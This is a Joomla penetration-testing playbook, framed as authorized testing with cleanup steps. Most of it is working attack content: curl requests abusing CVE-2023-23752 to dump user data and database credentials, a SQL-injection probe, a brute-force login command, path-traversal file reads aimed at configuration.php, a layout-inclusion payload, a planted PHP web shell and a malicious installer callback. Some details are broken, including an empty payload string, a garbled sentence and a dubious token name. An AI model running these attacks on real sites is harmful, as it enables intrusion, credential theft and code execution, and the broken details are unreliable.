# Joomla Pentest Playbook

## Target profile and preconditions

- Joomla CMS. Version and extension inventory drive every decision below.
- Document for each engagement: Joomla core version, PHP version, DB, template, installed components/plugins, media configuration, and whether the API routes are reachable.
- Distinguish access tiers used here: **anonymous**, **registered low-privilege (Author)**, **administrator**.
- Keep all test artifacts inside a controlled file (e.g. `/tmp/poc/`) and remove them post-test.

## Joomla usage statistics (context only)

**When to use:** to gauge which Joomla release lines are deployed in the wild and prioritize patching targets. Public, anonymous, opt-in telemetry — it is *not* a fingerprint of your target.

```bash
curl -s https://developer.joomla.org/stats/cms_version | python3 -m json.tool
```

Response fields: `data.cms_version` keyed by release with percentage share, plus `total` (anonymous sample size).

## Discovery and fingerprinting

**When to use:** first contact with an unknown host — confirm Joomla before touching any Joomla-specific path.

### Generator meta tag

```bash
curl -s https://www.joomla.org/ | grep -i joomla | grep -i generator
```

Apply the same to the target root; also check `<meta name="generator" content="Joomla! - Open Source Content Management">` on any landing page.

### robots.txt

- A Joomla install in a subfolder must have robots.txt moved to the site root, with the folder prefix applied to every path.
- Read it and note every disallowed path; it frequently exposes component, template, cache, and configuration paths.

```
# If the Joomla site is installed within a folder
# eg www.example.com/joomla/ then the robots.txt file
# MUST be moved to the site root
# eg www.example.com/robots.txt
# AND the joomla folder name MUST be prefixed to all of the
# paths.
```

### README.txt

- Left in place by the installer; leaks the exact release line.

```
1- What is this?
* This is a Joomla! installation/upgrade package to version 3.x
* Joomla! Official site: https://www.joomla.org
* Joomla! 3.9 version history - https://docs.joomla.org/Special:MyLanguage/Joomla_3.9_version_history
* Detailed changes in the Changelog: https://github.com/joomla/joomla-cms/commits/staging
```

### Version from static XML files

| Path | Field |
|---|---|
| `/administrator/manifests/files/joomla.xml` | Exact Joomla version |
| `/language/en-GB/en-GB.xml` | Joomla version |
| `/plugins/system/cache/cache.xml` | Approximate version only |

```bash
curl -s https://target.tld/administrator/manifests/files/joomla.xml | head -40
curl -s https://target.tld/language/en-GB/en-GB.xml | head -20
```

## Automated scanners

**When to use:** fast coverage of version + interesting URLs; always confirm every hit manually.

```bash
droopescan scan joomla --url http://joomla-site.local/
```

- droopescan coverage for Joomla is partial: version detection and interesting-URL checks only — no component or theme enumeration.

```bash
joomscan --ec -u https://joomla-site.local/
```

- JoomScan adds component enumeration and checks for exposed backup and log files.
- Validate each reported file by requesting it and inspecting the body for configuration data (database credentials, secret keys, `configuration.php` remnants). A 200 with a generic error page is not a finding.

## Unauthenticated API information disclosure (CVE-2023-23752)

**When to use:** Joomla 4.0.0 – 4.2.7 exposed. Check every Joomla 4 target regardless of other findings.

- Precondition: improper API access check on the REST API; exposure depends on the deployed configuration and which API routes are reachable.
- Fix: upgrade. Do not rely on route filtering or WAF rules as the control.

```bash
curl -s 'http://target.tld/api/v1/users?public=true'
curl -s 'http://target.tld/api/index.php/v1/config/application?public=true'
```

| Endpoint | Yields |
|---|---|
| `/api/v1/users?public=true` | User IDs, names, usernames, emails, groups |
| `/api/index.php/v1/config/application?public=true` | DB host/user/password, secret, debug, mail, paths |

Module: `scanner/http/joomla_api_improper_access_checks` (Metasploit).

- Note: many patched installs still expose *some* public API fields. Compare the response body against the expected public schema before reporting.

## JCTables front-end CRUD tasks

**When to use:** any target with the `com_jctables` component installed, even with no public menu item for it.

- Precondition: component installed. Reported Free edition through 1.10.31.2 affected; fixed in JCTables 1.21.1.
- Do not rely on homepage fingerprinting — rendering a table is opt-in, so the component can be present yet invisible.

```bash
curl -s 'http://target.tld/index.php?option=com_jctables&format=json&task=getdatarow'
```

- Affected front-end JSON tasks cover unauthenticated reads *and* writes.
- Read and write tasks have different configuration prerequisites: probe the read task first, then the write task, and record which is reachable.
- SQL injection oracle: feed a quoted input (`'`) into the table-selection parameter. A database error confirms the injection point; from there you can recover the unknown table prefix (e.g. the site's `#__` prefix) so later queries target the right tables.

## Credential attacks against the login

**When to use:** authorized credential testing against the Joomla login form; keep it bounded and rate-limited.

```bash
sudo python3 joomla-brute.py -u http://joomla-site.local/ -w /usr/share/metasploit-framework/data/wordlists/http_default_pass.txt -usr admin
```

- Start with the default `admin`/`admin` pair before any wordlist run.
- Record lockout behavior; Joomla/enable login attempt limits and rate limiting to avoid account lockout.
- On success, immediately determine the account's group — administrator vs. registered/author — it changes every downstream step.

## Media Manager search traversal and arbitrary file read

**When to use:** you hold a low-privilege account that can use Media Manager (e.g. an Author account) on an affected release.

- Precondition: authenticated session with Media Manager access; affected releases fixed in Joomla 5.4.6 and 6.1.1.
- Mechanism: the file-search endpoint validates the path parameter but passes the search term into a filesystem `glob()` pattern, so `../` escapes the configured images directory.
- `content=1` returns base64 file contents for permitted media extensions; directories can be enumerated even when their files are filtered out.

```bash
curl -G -b cookies.txt 'https://joomla-site.local/index.php' \
--data-urlencode 'option=com_media' --data-urlencode 'task=api.files' \
--data-urlencode 'format=json' --data-urlencode 'path=local-images:/' \
--data-urlencode 'search=/../../../../../etc/' \
--data-urlencode 'recursive=0' --data-urlencode 'mediatypes=0,1,2,3'
```

Execution order:

1. Establish a control: run a plain search term that stays inside the media root and save the baseline response.
2. Run the same request with `search=/../<harmless-dir-name>/` — depth depends on the site's media root, so adjust until the response changes.
3. Compare the two responses: a rejected path plus a successful listing outside the images directory is the boundary failure.
4. Only after the boundary is confirmed, read files with `content=1`, using the extension allow-list as your filter.
5. Prioritize `configuration.php` (DB creds, secret, mail creds) and `configuration.php.bak`, `.old`, `.save` variants.

## Template layout file inclusion

**When to use:** affected release *and* you can place a controlled PHP file under `html/<component>/<view>/<layout>.php` — otherwise this is a code-review item, not a live exploit.

- Precondition: a controlled file at the expected include path. A stock site ships no attacker-controlled file there, so a plain request cannot prove anything.
- Mechanism: the `layout` query parameter is split on `:`; the directory part is traversed to redirect the PHP include outside the configured templates directory. Affected releases fixed in Joomla 5.4.6 and 6.1.1.
- Test case: controlled file at `/tmp/poc/html/com_content/categories/default.php`.

```http
GET /index.php?option=com_content&view=categories&layout=../../../../tmp/poc:default
```

1. Place a marker-emitting file at the controlled path.
2. Request the traversal payload.
3. Compare against `layout=default`.
4. Success = the unique marker appears in the response. A normal page or a bare HTTP 200 proves nothing — a failed include can fail silently.

## RCE via administrator template editing

**When to use:** you hold administrator credentials on any Joomla release.

1. Open **Configuration → Templates** (bottom-left "Templates").
2. Click a template row — e.g. `protostar` under the Template column.
3. On the **Templates: Customise** page, open a page layout — e.g. `error.php`.
4. Insert the payload into the template source.
5. Save & Close.
6. Trigger the page and confirm execution.

```php
system($_GET['cmd']);
```

```bash
curl -s 'http://joomla-site.local/templates/protostar/error.php?cmd=id'
```

- Prefer `error.php` or `offline.php`: they render without site content, making output verification clean.
- Expect a 404-style Joomla error page when the template path is wrong — treat "no output" as inconclusive, and confirm with a marker such as `id`.

## Installer callback code execution

**When to use:** administrator session with a reachable Joomla back end — a second RCE route when template editing is monitored or blocked.

- Precondition: administrator access. The installer route is separate from template editing and needs admin rights even if an earlier database read did not.
- Mechanism: install a system plugin through `com_installer`; the plugin's `postflight()` callback writes a PHP file into a web-served directory before the install response returns.
- Cleanup note: the chain deletes the plugin files and the `#__extensions` row, but the written PHP file survives — enumerate and remove it.

```php
public function postflight($type, $parent) {
@file_put_contents(JPATH_ROOT . '/images/btcixlrwu.php',
' ');
$dir = JPATH_ROOT . '/plugins/system/jctpwn';
foreach ((array) glob($dir . '/*') as $f) { @unlink($f); }
@rmdir($dir);
Factory::getContainer()->get('DatabaseDriver')
->setQuery("DELETE FROM #__extensions WHERE element='jctpwn' AND folder='system'")->execute();
}
```

Steps:

1. Build a system-plugin package whose `postflight()` writes the payload into `images/`.
2. Install it via `com_installer` (System → Install / Discover).
3. Confirm the file landed: `GET /images/<name>.php`.
4. Execute via the written file; then delete the file, the plugin directory, and the extension row.

## XSS to RCE chains (JoomSploit)

**When to use:** you have found an XSS on a Joomla 3.x–5.x target and want to escalate to account creation or code execution.

```bash
python3 joomsploit.py -u http://joomla-site.local/
```

- Privilege escalation: creates a Joomla user.
- RCE via built-in template edit.
- Custom exploits for third-party Joomla plugins.
- Always run against a session you control; the tool writes configuration changes server-side.
- Validate the outcome by logging in as the created account and confirming its group.

## Session handling

```bash
curl -c cookies.txt -d 'username=<user>&passwd=<pass>&option=com_login&task=login&return=aW5kZXg=' \
  'http://joomla-site.local/index.php?option=com_login'
```

- Joomla CSRF tokens: capture `__cfm_mtoken` (or the 32-char legacy token) from the login page and include it in authenticated POSTs.
- Reuse `cookies.txt` with `-b cookies.txt` for all authenticated endpoint testing.

## Quick triage order

| # | Action | Access | Preflight |
|---|---|---|---|
| 1 | Generator meta, robots.txt, README.txt | anonymous | none |
| 2 | joomla.xml / en-GB.xml version read | anonymous | none |
| 3 | `droopescan`, then `joomscan --ec` | anonymous | none |
| 4 | API users/config disclosure | anonymous | Joomla 4.0.0–4.2.7 |
| 5 | `com_jctables` JSON tasks + quote-injection oracle | anonymous | component installed |
| 6 | Credential testing on login | anonymous | authorized, rate-limited |
| 7 | Media Manager traversal / file read | Author | Media Manager access |
| 8 | Layout inclusion | anonymous + controlled file | can place `html/<component>/<view>/<layout>.php` |
| 9 | Template edit RCE | admin | admin creds |
| 10 | Installer callback RCE | admin | admin session, back end reachable |
| 11 | XSS→RCE chain | any session | XSS confirmed |

## Cleanup

- Remove controlled PHP files (`/images/*.php`, template edits, `/tmp/poc`).
- Remove created accounts, plugins, and their `#__extensions` rows.
- Reset any template or configuration file modified during testing.
- Confirm each removal by re-requesting the artifact.
